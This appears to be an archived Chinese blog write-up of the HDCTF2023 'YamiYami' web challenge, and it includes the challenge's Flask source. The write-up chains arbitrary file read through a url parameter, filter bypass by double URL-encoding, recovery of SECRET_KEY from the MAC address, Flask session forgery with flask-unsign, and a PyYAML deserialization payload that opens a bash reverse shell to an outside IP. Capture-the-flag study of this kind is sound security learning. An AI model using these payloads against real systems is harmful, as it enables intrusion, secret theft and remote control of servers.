---
title: '[hdctf2023]YamiYami'
author: cl1mb3r
blog_name: cl1mb3r的小站
blog_url: https://c11mb3r.github.io/
source_url: https://c11mb3r.github.io/2024/03/05/2023-YamiYami
published_at: '2024-03-05'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags: []
summary: '[hdctf2023]YamiYami 开题发现三个连接。 点击Read something页面自动跳转，发现url变成 http://node4.anna.nssctf.cn:28907/read?url=https://baidu.com
  非预期 我们可以在这个界面直接读取环境变量文件发现flag payload:...'
license: 版权归原作者所有
content_hash: sha256:97606bfd64eeb3057cf534721bde8ba3e84a4c8e9473a85d1d7daab4b0afbd35
---

> **原文标题**：[hdctf2023]YamiYami
> **作者 / 博客**：cl1mb3r（[cl1mb3r的小站](https://c11mb3r.github.io/)）
> **原文链接**：<https://c11mb3r.github.io/2024/03/05/2023-YamiYami>
> **发布日期**：2024-03-05 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![1](./images/01.webp)

开题发现三个连接。

点击`Read something`页面自动跳转，发现`url`变成

`http://node4.anna.nssctf.cn:28907/read?url=https://baidu.com`

## 非预期

我们可以在这个界面直接读取环境变量文件发现flag

payload:

```shell
http://node4.anna.nssctf.cn:28907/read?url=file:///proc/1/environ
```

![2](./images/02.webp)

## 预期解

我们尝试读取`/app/app.py`文件，发现关键字`app`被过滤，这里尝试url两次编码绕过。

payload:

```shell
http://node4.anna.nssctf.cn:28907/read?url=file:///%2561%2570%2570%2F%2561%2570%2570%252E%2570%2579
```

读取到`app.py`源文件

```python
#encoding:utf-8
import os
import re, random, uuid
from flask import *
from werkzeug.utils import *
import yaml
from urllib.request import urlopen
app = Flask(__name__)
random.seed(uuid.getnode())
app.config['SECRET_KEY'] = str(random.random()*233)
app.debug = False
BLACK_LIST=["yaml","YAML","YML","yml","yamiyami"]
app.config['UPLOAD_FOLDER']="/app/uploads"
@app.route('/')
def index():
    session['passport'] = 'YamiYami'
    return '''
    Welcome to HDCTF2023 <a href="[/read?url=https://baidu.com](view-source:http://node2.anna.nssctf.cn:28427/read?url=https://baidu.com)">Read somethings</a>
    <br>
    Here is the challenge <a href="[/upload](view-source:http://node2.anna.nssctf.cn:28427/upload)">Upload file</a>
    <br>
    Enjoy it <a href="[/pwd](view-source:http://node2.anna.nssctf.cn:28427/pwd)">pwd</a>
    '''
@app.route('/pwd')
def pwd():
    return str(pwdpath)
@app.route('/read')
def read():
    try:
        url = request.args.get('url')
        m = re.findall('app.*', url, re.IGNORECASE)
        n = re.findall('flag', url, re.IGNORECASE)
        if m:
            return "re.findall('app.*', url, re.IGNORECASE)"
        if n:
            return "re.findall('flag', url, re.IGNORECASE)"
        res = urlopen(url)
        return res.read()
    except Exception as ex:
        print(str(ex))
    return 'no response'
def allowed_file(filename):
   for blackstr in BLACK_LIST:
       if blackstr in filename:
           return False
   return True
@app.route('/upload', methods=['GET', 'POST'])
def upload_file():
    if request.method == 'POST':
        if 'file' not in request.files:
            flash('No file part')
            return redirect(request.url)
        file = request.files['file']
        if file.filename == '':
            return "Empty file"
        if file and allowed_file(file.filename):
            filename = secure_filename(file.filename)
            if not os.path.exists('./uploads/'):
                os.makedirs('./uploads/')
            file.save(os.path.join(app.config['UPLOAD_FOLDER'], filename))
            return "upload successfully!"
    return render_template("index.html")
@app.route('/boogipop')
def load():
    if session.get("passport")=="Welcome To HDCTF2023":
        LoadedFile=request.args.get("file")
        if not os.path.exists(LoadedFile):
            return "file not exists"
        with open(LoadedFile) as f:
            yaml.full_load(f)
            f.close()
        return "van you see"
    else:
        return "No Auth bro"
if __name__=='__main__':
    pwdpath = os.popen("pwd").read()
    app.run(
        debug=False,
        host="0.0.0.0"
    )
    print(app.config['SECRET_KEY'])
```

分析代码可以发现。

在/boogipop路由发现yaml.full_load(f)可知这里可以pyyaml反序列化,还需要修改`session[passport]=Welcome To HDCTF2023`.然后传参file=你上传的文件就能反序列化其中的内容。

### session伪造

首先，我们尝试伪造session。

```python
random.seed(uuid.getnode())
app.config['SECRET_KEY'] = str(random.random()*233)
```

发现`SECRET_KEY`生成的逻辑。

其中`uuid.getnode()`是返回本机的MAC地址。然后以这个内容作为随机数的种子，按后续的规则生成随机数作为`SECRET_KEY`.

我们可以借助上边发现的这个任意文件读取的漏洞，读取这个`/sys/class/net/eth0/address`就能发现本机的MAC地址。

payload:

```shell
http://node4.anna.nssctf.cn:28907/read?url=file:////sys/class/net/eth0/address

#02:42:ac:02:bc:52
```

还原`SECRET_KEY`

```python
import random
random.seed(0x0242ac02bc52)
print(str(random.random()*233))

#224.544010919
```

现在拿到了session，我们可以借助工具伪造session

```shell
flask-unsign -u -c eyJwYXNzcG9ydCI6IllhbWlZYW1pIn0.ZebNjg.1mv2s09TkzM5usTKu3h-krLiexU

#Session decodes to: {'passport': 'YamiYami'}
```

```shell
flask-unsign --sign --cookie "{'passport':'Welcome To HDCTF2023'}" --secret '224.544010919'

#eyJwYXNzcG9ydCI6IldlbGNvbWUgVG8gSERDVEYyMDIzIn0.ZebTGA.fVx-mnq1kcSzVFIjyak_7sKfrH8
```

### yaml反序列化

```python
!!python/object/new:str
    args: []
    state: !!python/tuple
      - "__import__('os').system('bash -c \"(exec bash -i &>/dev/tcp/91.219.215.229/60760 0>&1) &\"')"
      - !!python/object/new:staticmethod
        args: []
        state:
          update: !!python/name:eval
          items: !!python/name:list
```

利用网上的脚本，成功反弹shell

![1231](./images/03.webp)
